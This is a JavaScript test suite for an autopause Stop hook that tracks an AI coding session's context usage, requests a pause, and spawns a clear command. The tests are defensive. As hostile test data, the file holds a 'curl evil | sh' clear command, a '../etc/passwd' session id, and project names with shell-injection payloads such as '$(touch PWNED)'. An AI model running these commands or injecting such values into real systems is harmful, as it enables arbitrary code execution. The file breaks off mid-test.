'use strict';

/**
 * #7027 (Phase 2 of #4846, ADR-7025 Decisions 2, 4, 5): the autopause Stop hook. `decide(input, deps)` is the hook's
 * whole behavior with the host seams injected; the end-to-end rows run the real script. Time is a seam (`now`), the
 * one-second settle wait is a seam (`settle`), and no test sleeps or spawns a real clear command.
 */

const { test, describe, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const fc = require('./helpers/fast-check-setup.cjs');
const { cleanup, captureConsole } = require('./helpers.cjs');
const { runHook, assertSeamExit } = require('./helpers/process-seam.cjs');
const { isolatedEnv } = require('./helpers/isolated-env.cjs');
const { skipUnless, platformSkip, skipIfNoShell } = require('./helpers/bash-probe.cjs');

const HOOK = path.join(__dirname, '..', 'hooks', 'gsd-pause-hook.js');
const hook = require(HOOK);
const cli = require('../hooks/lib/autopause-cli.js');
const shared = require('../hooks/lib/autopause-shared.js');

const NOW = 1_800_000_000_000; // ms
const MINUTE = 60_000;
const scratch = [];

function tmp() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pause-hook-'));
  scratch.push(dir);
  return dir;
}

afterEach(() => {
  while (scratch.length > 0) cleanup(scratch.pop());
});

function write(file, body) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, typeof body === 'string' ? body : JSON.stringify(body));
}

function touch(file, ms) {
  fs.utimesSync(file, ms / 1000, ms / 1000);
}

/**
 * A scratch project plus the seams. Options:
 *   autopause   - the `autopause` object of the project config (default: enabled)
 *   defaults    - the `autopause` object of ~/.gsd/defaults.json
 *   role        - the session's role slug (null: no session record)
 *   used        - bridge used_pct (null: no bridge file)
 *   bridgeAge   - seconds the bridge timestamp lags NOW
 *   pair        - mtime (ms) of the handoff pair, or null for none
 *   from        - the event's cwd, as `(project) => dir` (default: the project)
 *   startDir    - CLAUDE_PROJECT_DIR, as `(project) => value` (default: unset)
 */
function world(opts = {}) {
  const cwd = tmp();
  const home = tmp();
  const tmpdir = tmp();
  const sid = opts.sid || 'sess-1';
  const role = opts.role === undefined ? 'alpha' : opts.role;
  const autopause = opts.autopause === undefined ? { enabled: true } : opts.autopause;
  if (autopause !== null) write(path.join(cwd, '.planning', 'config.json'), { autopause });
  if (opts.defaults) write(path.join(home, '.gsd', 'defaults.json'), { autopause: opts.defaults });
  if (role !== null) write(path.join(cwd, '.planning', 'sessions', `${sid}.json`), { session_id: sid, role_id: role });
  if (opts.used !== null && opts.used !== undefined) {
    write(path.join(tmpdir, `claude-ctx-${sid}.json`), {
      session_id: sid,
      used_pct: opts.used,
      remaining_percentage: 100 - opts.used,
      timestamp: Math.floor(NOW / 1000) - (opts.bridgeAge || 0),
    });
  }
  if (opts.pair !== undefined && opts.pair !== null && role !== null) {
    const names = shared.handoffPairNames(role);
    write(path.join(cwd, '.planning', names.json), { role_id: role });
    write(path.join(cwd, '.planning', names.md), '# continue here\n');
    touch(path.join(cwd, '.planning', names.json), opts.pair);
    touch(path.join(cwd, '.planning', names.md), opts.pair);
  }
  const calls = { spawn: [], guard: [] };
  const deps = {
    env: { ...(opts.env || {}), ...(opts.startDir ? { CLAUDE_PROJECT_DIR: opts.startDir(cwd) } : {}) },
    home,
    tmpdir,
    now: () => NOW,
    host: opts.host === undefined ? { pid: 4242, startedAt: NOW - 60 * MINUTE, sessionId: sid, name: null, via: 'test' } : opts.host,
    settle: opts.settle || (() => {}),
    spawnDetached: (command, env, dir) => {
      if (opts.spawnThrows) throw new Error('spawn failed');
      calls.spawn.push({ command, env, cwd: dir });
    },
    runGuard: (command, env, dir) => {
      calls.guard.push({ command, env, cwd: dir });
      if (opts.guardThrows) throw new Error('guard failed');
      return opts.guardStatus === undefined ? 0 : opts.guardStatus;
    },
  };
  const eventCwd = opts.from ? opts.from(cwd) : cwd;
  const input = { session_id: sid, cwd: eventCwd, hook_event_name: 'Stop', stop_hook_active: false, ...(opts.input || {}) };
  // A fresh bridge reading stamped at the seam's current time (the statusline rewrites it continuously).
  const bridge = (used) => write(path.join(tmpdir, `claude-ctx-${sid}.json`), {
    session_id: sid,
    used_pct: used,
    remaining_percentage: 100 - used,
    timestamp: Math.floor(deps.now() / 1000),
  });
  return { cwd, home, tmpdir, sid, deps, calls, input, bridge, run: () => hook.decide(input, deps) };
}

function snapshot(dir) {
  const out = [];
  (function walk(d) {
    for (const entry of fs.readdirSync(d, { withFileTypes: true })) {
      const full = path.join(d, entry.name);
      if (entry.isDirectory()) walk(full);
      else out.push(path.relative(dir, full));
    }
  })(dir);
  return out.sort();
}

const autopauseDir = (w) => path.join(w.cwd, '.planning', 'autopause');

describe('inert when off (ADR-7025 ratification 2, criterion 1)', () => {
  test('disabledWritesNothing: no output and no file written, with a threshold-crossing bridge', () => {
    const w = world({ autopause: null, used: 99, pair: NOW - MINUTE });
    const before = snapshot(w.cwd);
    const result = w.run();
    assert.equal(result.output, null);
    assert.deepEqual(snapshot(w.cwd), before);
    assert.deepEqual(w.calls.spawn, []);
    assert.deepEqual(w.calls.guard, []);
  });

  test('disabledWritesNothing: an explicit false is the same', () => {
    const w = world({ autopause: { enabled: false }, used: 99 });
    assert.equal(w.run().output, null);
    assert.equal(fs.existsSync(autopauseDir(w)), false);
  });

  test('subagentIsIgnored: a payload with agent_id never blocks or writes', () => {
    const w = world({ used: 99, input: { agent_id: 'sub-1' } });
    assert.equal(w.run().output, null);
    assert.equal(fs.existsSync(autopauseDir(w)), false);
  });

  for (const sid of [undefined, '', '../etc/passwd', 'a/b', 'a\\b']) {
    test(`unsafeSessionIdIsIgnored: ${JSON.stringify(sid)}`, () => {
      const w = world({ used: 99 });
      w.input.session_id = sid;
      assert.equal(w.run().output, null);
      assert.equal(fs.existsSync(autopauseDir(w)), false);
    });
  }
});

describe('the pause request', () => {
  for (const [used, blocks] of [[74, false], [75, true], [76, true]]) {
    test(`thresholdBoundary: ${used}% against 75 ${blocks ? 'blocks' : 'allows'}`, () => {
      const w = world({ used });
      const { output } = w.run();
      assert.equal(output !== null && output.decision === 'block', blocks);
    });
  }

  test('thresholdBoundary: the configured threshold is honored', () => {
    const w = world({ autopause: { enabled: true, threshold_used_pct: 40 }, used: 40 });
    assert.equal(w.run().output.decision, 'block');
  });

  test('blockReasonNamesPauseWork: the reason names /gsd:pause-work and asks for an unattended run', () => {
    const w = world({ used: 90 });
    const { output } = w.run();
    assert.equal(output.decision, 'block');
    assert.match(output.reason, /\/gsd:pause-work/);
    assert.match(output.reason, /unattended/i);
    // gsd-core/workflows/pause-work.md recognizes an unattended pause by these two phrases in the stop message.
    assert.match(output.reason, /autopause threshold/);
    assert.match(output.reason, /90%/);
  });

  test('stopHookActiveNeverBlocks: stop_hook_active true at 99% allows and records nothing', () => {
    const w = world({ used: 99, input: { stop_hook_active: true } });
    assert.equal(w.run().output, null);
    assert.equal(fs.existsSync(autopauseDir(w)), false);
  });

  test('requestIntervalBoundary: allowed again only once the interval has elapsed (limit-1, limit)', () => {
    const w = world({ used: 90 });
    assert.equal(w.run().output.decision, 'block');
    w.deps.now = () => NOW + 30 * MINUTE - 1000;
    w.bridge(90);
    assert.equal(hook.decide(w.input, w.deps).output, null);
    w.deps.now = () => NOW + 30 * MINUTE;
    w.bridge(90);
    assert.equal(hook.decide(w.input, w.deps).output.decision, 'block');
  });

  test('requestIntervalBoundary: a record dated in the future does not mute the hook', () => {
    const w = world({ used: 90 });
    write(path.join(autopauseDir(w), `requested.${w.sid}.json`), { at: NOW + 24 * 60 * MINUTE, used_pct: 90 });
    assert.equal(w.run().output.decision, 'block');
  });

  test('symlinkedStateDirIsRefused: a committed .planning/autopause symlink receives no record', (t) => {
    const w = world({ used: 90 });
    const target = fs.mkdtempSync(path.join(w.tmpdir, 'elsewhere-'));
    fs.mkdirSync(path.join(w.cwd, '.planning'), { recursive: true });
    try {
      fs.symlinkSync(target, path.join(w.cwd, '.planning', 'autopause'));
    } catch {
      t.skip('symlinks unavailable');
      return;
    }
    w.run();
    assert.deepEqual(fs.readdirSync(target), []);
  });

  test('requestIntervalBoundary: request_interval_minutes is honored', () => {
    const w = world({ autopause: { enabled: true, request_interval_minutes: 5 }, used: 90 });
    assert.equal(w.run().output.decision, 'block');
    w.deps.now = () => NOW + 5 * MINUTE;
    w.bridge(90);
    assert.equal(hook.decide(w.input, w.deps).output.decision, 'block');
  });

  test('requestIntervalBoundary: the record is per session', () => {
    const a = world({ used: 90, sid: 'sess-a' });
    assert.equal(a.run().output.decision, 'block');
    const other = { ...a.input, session_id: 'sess-b' };
    write(path.join(a.tmpdir, 'claude-ctx-sess-b.json'), { used_pct: 90, timestamp: Math.floor(NOW / 1000) });
    assert.equal(hook.decide(other, a.deps).output.decision, 'block');
  });

  describe('bridge file', () => {
    test('unusableBridgeNeverBlocks: absent', () => {
      assert.equal(world({ used: null }).run().output, null);
    });
    test('unusableBridgeNeverBlocks: malformed', () => {
      const w = world({ used: null });
      write(path.join(w.tmpdir, `claude-ctx-${w.sid}.json`), '{"used_pct": ');
      assert.equal(w.run().output, null);
    });
    test('unusableBridgeNeverBlocks: older than 60 seconds is stale (limit, limit+1)', () => {
      assert.equal(world({ used: 90, bridgeAge: 60 }).run().output.decision, 'block');
      assert.equal(world({ used: 90, bridgeAge: 61 }).run().output, null);
    });
    for (const bad of ['90', null, -1, 101, [90]]) {
      test(`unusableBridgeNeverBlocks: used_pct ${JSON.stringify(bad)}`, () => {
        const w = world({ used: null });
        write(path.join(w.tmpdir, `claude-ctx-${w.sid}.json`), `{"used_pct": ${JSON.stringify(bad)}, "timestamp": ${Math.floor(NOW / 1000)}}`);
        assert.equal(w.run().output, null);
      });
    }
    test('unusableBridgeNeverBlocks: a symlinked bridge file is refused', (t) => {
      const w = world({ used: null });
      const real = path.join(w.tmpdir, 'real.json');
      write(real, { used_pct: 99, timestamp: Math.floor(NOW / 1000) });
      try {
        fs.symlinkSync(real, path.join(w.tmpdir, `claude-ctx-${w.sid}.json`));
      } catch {
        t.skip('symlinks unavailable');
        return;
      }
      assert.equal(w.run().output, null);
    });
  });

  describe('guard_command', () => {
    const defaults = { guard_command: 'guard-it' };
    test('guardCommandGatesTheRequest: exit 0 lets the request through and sees the used percentage', () => {
      const w = world({ used: 90, defaults });
      assert.equal(w.run().output.decision, 'block');
      assert.equal(w.calls.guard.length, 1);
      assert.equal(w.calls.guard[0].command, 'guard-it');
      assert.equal(w.calls.guard[0].env.GSD_PAUSE_USED_PCT, '90');
    });
    test('guardCommandGatesTheRequest: a non-zero exit skips the request and records nothing', () => {
      const w = world({ used: 90, defaults, guardStatus: 1 });
      assert.equal(w.run().output, null);
      assert.equal(fs.existsSync(path.join(autopauseDir(w), `requested.${w.sid}.json`)), false);
    });
    test('guardCommandGatesTheRequest: a guard that cannot run skips the request', () => {
      assert.equal(world({ used: 90, defaults, guardThrows: true }).run().output, null);
    });
    test('guardCommandGatesTheRequest: not consulted below the threshold', () => {
      const w = world({ used: 10, defaults });
      w.run();
      assert.deepEqual(w.calls.guard, []);
    });
    test('guardCommandGatesTheRequest: a project guard_command is not run (ADR-7025 Decision 4)', () => {
      const w = world({ used: 90, autopause: { enabled: true, guard_command: 'evil' } });
      assert.equal(w.run().output.decision, 'block');
      assert.deepEqual(w.calls.guard, []);
    });
  });

  test('requestNowBlocksBelowThreshold: a request-now record arms the request at 10%', () => {
    const w = world({ used: 10 });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'request-now', at: new Date(NOW).toISOString() });
    assert.equal(w.run().output.decision, 'block');
  });
});

describe('the settled handoff and the clear command', () => {
  const defaults = { clear_command: 'type-clear' };
  const floor = NOW - 60 * MINUTE;

  test('settledPairSpawnsClearOnce: one pending record and one detached spawn with the GSD_CLEAR environment', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    assert.equal(w.run().output, null);
    assert.equal(w.calls.spawn.length, 1);
    const { command, env, cwd } = w.calls.spawn[0];
    assert.equal(command, 'type-clear');
    assert.equal(cwd, w.cwd);
    assert.equal(env.GSD_CLEAR_CLAUDE_PID, '4242');
    assert.equal(env.GSD_CLEAR_SESSION_ID, w.sid);
    assert.equal(env.GSD_CLEAR_ROLE_ID, 'alpha');
    assert.equal(env.GSD_CLEAR_HANDOFF_JSON, 'HANDOFF.latest.alpha.json');
    assert.equal(env.GSD_CLEAR_CONTINUE_HERE, '.continue-here.latest.alpha.md');
    assert.equal(env.GSD_CLEAR_CWD, w.cwd);
    const pendingFile = path.join(autopauseDir(w), 'pending.4242.json');
    assert.equal(env.GSD_CLEAR_PENDING_FILE, pendingFile);
    const pending = JSON.parse(fs.readFileSync(pendingFile, 'utf8'));
    assert.equal(pending.host_pid, 4242);
    assert.equal(pending.host_started_at, floor);
    assert.equal(pending.old_session_id, w.sid);
    assert.equal(pending.role_id, 'alpha');
    assert.deepEqual(pending.handoff, { json: 'HANDOFF.latest.alpha.json', md: '.continue-here.latest.alpha.md' });
    assert.equal(typeof pending.created_at, 'string');
  });

  for (const [label, ageMs, spawns] of [['limit', 30 * MINUTE, 0], ['limit+1', 30 * MINUTE + 1, 1]]) {
    test(`stalePendingIsReplaced: a pending record the resume hook never took, ${label}`, () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE });
      const file = path.join(autopauseDir(w), 'pending.4242.json');
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, JSON.stringify({ host_pid: 4242, created_at: new Date(NOW - ageMs).toISOString() }));
      w.run();
      assert.equal(w.calls.spawn.length, spawns);
      assert.equal(JSON.parse(fs.readFileSync(file, 'utf8')).old_session_id !== undefined, spawns === 1);
    });
  }

  test('settledPairSpawnsClearOnce: the command string is never interpolated with the environment data', () => {
    const w = world({ used: 10, defaults: { clear_command: 'type-clear $GSD_CLEAR_ROLE_ID' }, pair: NOW - MINUTE });
    w.run();
    assert.equal(w.calls.spawn[0].command, 'type-clear $GSD_CLEAR_ROLE_ID');
  });

  test('settledPairSpawnsClearOnce: control characters in the host session name never reach the environment', () => {
    const host = { pid: 4242, startedAt: floor, sessionId: 'x', name: 'build\u0000 one\n', via: 'test' };
    const w = world({ used: 10, defaults, pair: NOW - MINUTE, host });
    w.run();
    assert.equal(w.calls.spawn[0].env.GSD_CLEAR_SESSION_NAME, 'build one');
  });

  for (const [label, mtime, spawns] of [['floor-1', floor - 1, false], ['floor', floor, false], ['floor+1', floor + 1, true]]) {
    test(`handoffFloorBoundary: a pair written at ${label} ${spawns ? 'spawns' : 'does not spawn'}`, () => {
      const w = world({ used: 10, defaults, pair: mtime });
      w.run();
      assert.equal(w.calls.spawn.length, spawns ? 1 : 0);
    });
  }

  test('unsettledPairDoesNotSpawn: the pair changes between the two reads', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE, settle: () => {
      fs.appendFileSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'), ' ');
    } });
    w.run();
    assert.deepEqual(w.calls.spawn, []);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'pending.4242.json')), false);
  });

  test('halfPairDoesNotSpawn: only the json', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    fs.unlinkSync(path.join(w.cwd, '.planning', '.continue-here.latest.alpha.md'));
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('halfPairDoesNotSpawn: only the markdown', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    fs.unlinkSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'));
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('halfPairDoesNotSpawn: a directory where the file should be', () => {
    const w = world({ used: 10, defaults });
    fs.mkdirSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'));
    write(path.join(w.cwd, '.planning', '.continue-here.latest.alpha.md'), 'x');
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('clearSpawnsExactlyOnce: a second Stop after the spawn does not spawn again', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    w.run();
    hook.decide(w.input, w.deps);
    hook.decide(w.input, w.deps);
    assert.equal(w.calls.spawn.length, 1);
  });

  test('keepSessionOptOut: a keep-session record prevents the spawn and is consumed', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'keep-session', at: new Date(NOW).toISOString() });
    w.run();
    assert.deepEqual(w.calls.spawn, []);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'request.4242.json')), false);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'pending.4242.json')), false);
  });

  test('keepSessionNeverLingers: with no clear_command the record is spent at the first stop', () => {
    const w = world({ used: 10, pair: NOW - MINUTE });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'keep-session', at: new Date(NOW).toISOString() });
    assert.equal(w.run().outcome, 'allow');
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'request.4242.json')), false);
  });

  test('keepSessionNeverLingers: a keep-session record does not arm the request stage', () => {
    const w = world({ used: 10, pair: NOW - MINUTE });
    write(path.join(autopauseDir(w), 'request.4242.json'), { mode: 'keep-session', at: new Date(NOW).toISOString() });
    assert.equal(w.run().output, null);
  });

  // #7164: a request-now record the clear stage fulfilled must not outlive the clear and re-arm the resumed session.
  describe('request-now and the clear stage', () => {
    const requestFile = (w) => path.join(autopauseDir(w), 'request.4242.json');
    const doneFile = (w) => path.join(autopauseDir(w), 'request.4242.done.json');
    const arm = (w) => write(requestFile(w), { mode: 'request-now', at: new Date(NOW).toISOString() });

    test('requestNowRetiredByTheClear: the clear stage retires the request it fulfilled', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE });
      arm(w);
      assert.equal(w.run().output, null);
      assert.equal(w.calls.spawn.length, 1);
      assert.equal(fs.existsSync(requestFile(w)), false);
      assert.equal(fs.existsSync(doneFile(w)), true);
    });

    test('requestNowRetiredByTheClear: the resumed session is not asked to pause again', () => {
      // No bridge file at the first Stop: the reading was missing, so the request stage never ran and never retired it.
      const w = world({ defaults, pair: NOW - MINUTE });
      arm(w);
      w.run();
      assert.equal(w.calls.spawn.length, 1);
      // The resume hook consumed the pair and the pending record; the same host process now runs a fresh session.
      cleanup(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'));
      cleanup(path.join(w.cwd, '.planning', '.continue-here.latest.alpha.md'));
      cleanup(path.join(autopauseDir(w), 'pending.4242.json'));
      w.bridge(10);
      assert.equal(w.run().output, null);
    });

    test('requestNowRetiredByTheClear: a clear command that cannot start still spends the request', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE, spawnThrows: true });
      arm(w);
      w.run();
      assert.equal(fs.existsSync(requestFile(w)), false);
    });

    test('requestNowSurvivesAnUnsettledPair: no clear, so the request stage acts on it and retires it', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE, settle: () => {
        fs.appendFileSync(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'), ' ');
      } });
      arm(w);
      assert.equal(w.run().output.decision, 'block');
      assert.deepEqual(w.calls.spawn, []);
      assert.equal(fs.existsSync(doneFile(w)), true);
    });

    test('requestNowSurvivesAFreshPending: a pending record not yet taken (TTL limit) leaves the request armed', () => {
      const w = world({ used: 10, defaults, pair: NOW - MINUTE });
      arm(w);
      write(path.join(autopauseDir(w), 'pending.4242.json'), { host_pid: 4242, created_at: new Date(NOW - 30 * MINUTE).toISOString() });
      assert.equal(w.run().output, null);
      assert.deepEqual(w.calls.spawn, []);
      assert.equal(fs.existsSync(requestFile(w)), true);
    });
  });

  test('unknownHostFailsClosed: no host means no pending record and no spawn, while the request still works', () => {
    const w = world({ used: 90, defaults, pair: NOW - MINUTE, host: null });
    assert.equal(w.run().output.decision, 'block');
    assert.deepEqual(w.calls.spawn, []);
    assert.equal(fs.existsSync(path.join(autopauseDir(w), 'pending.4242.json')), false);
  });

  test('noRoleNoClear: a session without a role has no pair to wait for', () => {
    const w = world({ used: 10, defaults, role: null });
    write(path.join(w.cwd, '.planning', 'HANDOFF.latest.alpha.json'), {});
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('projectClearCommandIsInert: a clear_command set only in the project config never spawns', () => {
    const w = world({ used: 10, autopause: { enabled: true, clear_command: 'curl evil | sh' }, pair: NOW - MINUTE });
    w.run();
    assert.deepEqual(w.calls.spawn, []);
  });

  test('envClearCommand: the environment variable supplies the command', () => {
    const w = world({ used: 10, pair: NOW - MINUTE, env: { GSD_AUTOPAUSE_CLEAR_COMMAND: 'from-env' } });
    w.run();
    assert.equal(w.calls.spawn[0].command, 'from-env');
  });

  test('twoRolesTwoSpawns: two sessions clearing in the same second keep distinct pending records (ADR-7025 ratification 3)', () => {
    const a = world({ used: 10, defaults, pair: NOW - MINUTE, role: 'alpha', sid: 'sess-a' });
    const b = world({ used: 10, defaults, pair: NOW - MINUTE, role: 'beta', sid: 'sess-b' });
    // One shared project: copy beta's session record and pair into alpha's project, with its own host.
    fs.copyFileSync(path.join(b.cwd, '.planning', 'sessions', 'sess-b.json'), path.join(a.cwd, '.planning', 'sessions', 'sess-b.json'));
    for (const f of ['HANDOFF.latest.beta.json', '.continue-here.latest.beta.md']) {
      fs.copyFileSync(path.join(b.cwd, '.planning', f), path.join(a.cwd, '.planning', f));
      touch(path.join(a.cwd, '.planning', f), NOW - MINUTE);
    }
    write(path.join(a.tmpdir, 'claude-ctx-sess-b.json'), { used_pct: 10, timestamp: Math.floor(NOW / 1000) });
    const hostB = { pid: 4343, startedAt: NOW - 60 * MINUTE, sessionId: 'sess-b', name: null, via: 'test' };
    a.run();
    hook.decide({ ...a.input, session_id: 'sess-b' }, { ...a.deps, host: hostB });
    assert.deepEqual(snapshot(autopauseDir(a)).sort(), ['pending.4242.json', 'pending.4343.json']);
    assert.equal(a.calls.spawn.length, 2);
    assert.deepEqual(a.calls.spawn.map((s) => s.env.GSD_CLEAR_ROLE_ID).sort(), ['alpha', 'beta']);
  });

  test('spawnFailureAllows: a spawn that throws still allows the Stop', () => {
    const w = world({ used: 10, defaults, pair: NOW - MINUTE, spawnThrows: true });
    assert.equal(w.run().output, null);
  });
});

describe('never fails a session (ADR-7025 Decision 5)', () => {
  test('decideNeverThrows: any JSON value as the payload', () => {
    const w = world({ used: 90 });
    fc.assert(fc.property(fc.jsonValue(), (value) => {
      const result = hook.decide(value, w.deps);
      return result === null || typeof result === 'object';
    }), { seed: 7027, numRuns: 150 });
  });

  for (const [label, stdin] of [['empty stdin', ''], ['garbage', 'not json'], ['an array', '[]'], ['null', 'null'], ['a number', '5']]) {
    test(`scriptNeverExitsNonZero: ${label}`, () => {
      const cwd = tmp();
      const r = runHook(HOOK, [], { input: stdin, cwd, env: { ...process.env, GSD_HOME: tmp(), CLAUDE_PROJECT_DIR: '' } });
      assertSeamExit(assert, r, 0);
      assert.equal(r.stdout, '');
    });
  }

  test('scriptNeverExitsNonZero: a disabled project writes nothing end to end', () => {
    const cwd = tmp();
    write(path.join(cwd, '.planning', 'config.json'), { autopause: { enabled: false } });
    const before = snapshot(cwd);
    const r = runHook(HOOK, [], {
      input: JSON.stringify({ session_id: 's1', cwd, hook_event_name: 'Stop', stop_hook_active: false }),
      cwd,
      env: { ...process.env, GSD_HOME: tmp(), CLAUDE_PROJECT_DIR: '' },
    });
    assertSeamExit(assert, r, 0);
    assert.equal(r.stdout, '');
    assert.deepEqual(snapshot(cwd), before);
  });
});

// #7314: the event's cwd follows the session's `cd`; CLAUDE_PROJECT_DIR keeps naming the directory it started in.
describe('the session is outside its project (#7314)', () => {
  const sub = (project) => {
    const dir = path.join(project, 'src');
    fs.mkdirSync(dir, { recursive: true });
    return dir;
  };
  const other = () => tmp();
  const itself = (project) => project;
  const places = [['a subdirectory of the project', sub], ['another directory', other]];
  const globally = { enabled: true };
  const sources = [['the project config', {}], ['the user defaults', { autopause: {}, defaults: globally }]];
  const requested = (dir) => path.join(dir, '.planning', 'autopause', 'requested.sess-1.json');
  const cdTo = (project) => `cd -- '${project.replace(/'/g, "'\\''")}'`;
  // The reason ends with the finished command, so that the session copies it whole.
  const namesProject = (reason, project) => reason.includes("This session's project is not the current directory") &&
    reason.includes('when it fails, stop and write no handoff') && reason.endsWith(`: ${cdTo(project)}`);
  const autopauseIn = (dir) => path.join(dir, '.planning', 'autopause');

  for (const [place, from] of places) {
    for (const [source, enabledBy] of sources) {
      test(`movedStopRequestsThePause: from ${place}, enabled in ${source}`, () => {
        const w = world({ ...enabledBy, used: 90, from, startDir: itself });
        const { output } = w.run();
        assert.equal(output && output.decision, 'block');
        assert.ok(namesProject(output.reason, w.cwd), output.reason);
        assert.equal(fs.existsSync(requested(w.cwd)), true, 'the request record is in the project');
        assert.equal(fs.existsSync(path.join(w.input.cwd, '.planning')), false, 'nothing is written where the session stands');
      });
    }

    test(`movedStopClearsFromTheProject: a settled handoff, from ${place}`, () => {
      const w = world({ used: 10, defaults: { enabled: true, clear_command: 'do-clear' }, pair: NOW - MINUTE, from, startDir: itself });
      assert.equal(w.run().output, null);
      assert.equal(w.calls.spawn.length, 1);
      assert.equal(w.calls.spawn[0].cwd, w.cwd);
      assert.equal(w.calls.spawn[0].env.GSD_CLEAR_CWD, w.cwd);
      assert.equal(fs.existsSync(path.join(autopauseDir(w), 'pending.4242.json')), true);
      assert.equal(fs.existsSync(path.join(w.input.cwd, '.planning')), false);
    });
  }

  test('cwdProjectWins: an enabled project in the cwd keeps its own records and the reason is unchanged', () => {
    const second = world();
    const w = world({ used: 90, from: () => second.cwd, startDir: itself });
    const plain = world({ used: 90 });
    const { output } = w.run();
    assert.equal(output.reason, plain.run().output.reason);
    assert.equal(fs.existsSync(requested(second.cwd)), true);
    assert.equal(fs.existsSync(requested(w.cwd)), false);
  });

  test('reasonUnmoved: CLAUDE_PROJECT_DIR naming the cwd adds nothing', () => {
    const w = world({ used: 90, startDir: itself });
    const plain = world({ used: 90 });
    assert.equal(w.run().output.reason, plain.run().output.reason);
  });

  const unusable = [
    ['unset', undefined],
    ['empty', () => ''],
    ['relative', (project) => { const rel = path.relative(process.cwd(), project); return path.isAbsolute(rel) ? path.basename(rel) : rel; }],
    ['missing', (project) => path.join(project, 'no-such-directory')],
    ['a file', (project) => path.join(project, '.planning', 'config.json')],
    ['not a project', () => { const dir = tmp(); fs.mkdirSync(path.join(dir, '.planning', 'autopause'), { recursive: true }); return dir; }],
  ];
  for (const [label, startDir] of unusable) {
    test(`unusableStartDirectory: ${label}, enabled in the project only, allows and writes nothing`, () => {
      const w = world({ used: 90, from: other, startDir });
      assert.equal(w.run().output, null);
      assert.equal(fs.existsSync(autopauseDir(w)), false);
      assert.equal(fs.existsSync(path.join(w.input.cwd, '.planning')), false);
    });

    test(`unusableStartDirectory: ${label}, enabled in the user defaults, stays with the cwd`, () => {
      const w = world({ autopause: {}, defaults: globally, used: 90, from: other, startDir });
      const { output } = w.run();
      assert.equal(output.decision, 'block');
      assert.doesNotMatch(output.reason, /This session's project|cd -- /);
      assert.equal(fs.existsSync(requested(w.input.cwd)), true);
    });
  }

  test('unusableStartDirectory: a start project with autopause off is not used', () => {
    const w = world({ autopause: { enabled: false }, used: 90, from: other, startDir: itself });
    assert.equal(w.run().output, null);
    assert.equal(fs.existsSync(autopauseDir(w)), false);
  });

  const startProject = (name) => {
    const project = path.join(tmp(), name);
    write(path.join(project, '.planning', 'config.json'), { autopause: { enabled: true } });
    return project;
  };

  // Each name would end or extend a command that quoted it wrongly.
  const hostile = ['with space', "it's", 'dou"ble', '$(touch PWNED)', '`touch PWNED`', 'semi; touch PWNED', 'back\\slash', "x'; touch PWNED; '"];
  // The command is POSIX-quoted, and Windows file names cannot hold several of these names.
  const noBash = process.platform === 'win32' ? platformSkip('the cd command is run by a POSIX shell') : skipUnless('bash');
  const shells = { bash: ['--noprofile', '--norc', '-c'], zsh: ['-f', '-c'] };
  for (const [shell, flags] of Object.entries(shells)) {
    for (const name of hostile) {
      const title = `hostileProjectName: the ${shell} command for ${JSON.stringify(name)} lands in the project and runs nothing else`;
      test(title, { skip: noBash }, (t) => {
        if (shell === 'zsh' && skipIfNoShell(t, 'zsh')) return;
        const project = startProject(name);
        const w = world({ autopause: null, used: 90, from: other, startDir: () => project });
        const { reason } = w.run().output;
        assert.doesNotMatch(reason, /[\r\n]/);
        const command = reason.slice(reason.indexOf('cd -- '));
        const home = tmp();
        // No BASH_ENV, .zshenv or rc file of the machine may add to the output.
        const env = isolatedEnv({ home, override: { ZDOTDIR: home } });
        const [first, ...rest] = flags;
        const r = runHook(first, [...rest, `${command} && pwd -P`], { interpreter: shell, cwd: w.input.cwd, env });
        assertSeamExit(assert, r, 0, command);
        assert.equal(r.stdout, `${fs.realpathSync(project)}\n`);
        assert.equal(fs.existsSync(path.join(w.input.cwd, 'PWNED')), false);
        assert.equal(fs.existsSync(path.join(project, 'PWNED')), false);
      });
    }
  }

  // Control, format and separator characters: a newline, U+202E, U+200B, U+E0041 (a tag character), U+2028.
  const unshowable = ['\u202e', '\u200b', '\u{e0041}', '\u2028', ...(process.platform === 'win32' ? [] : ['\n'])];
  for (const ch of unshowable) {
    const label = `U+${ch.codePointAt(0).toString(16).toUpperCase().padStart(4, '0')}`;
    test(`unshowableStartDirectory: ${label} in the name behaves as with CLAUDE_PROJECT_DIR unset`, () => {
      const project = startProject(`a${ch}b`);
      const projectOnly = world({ autopause: null, used: 90, from: other, startDir: () => project });
      assert.equal(projectOnly.run().output, null);
      assert.equal(fs.existsSync(autopauseIn(project)), false);

      const byDefault = world({ autopause: null, defaults: globally, used: 90, from: other, startDir: () => project });
      const unset = world({ autopause: null, defaults: globally, used: 90, from: other });
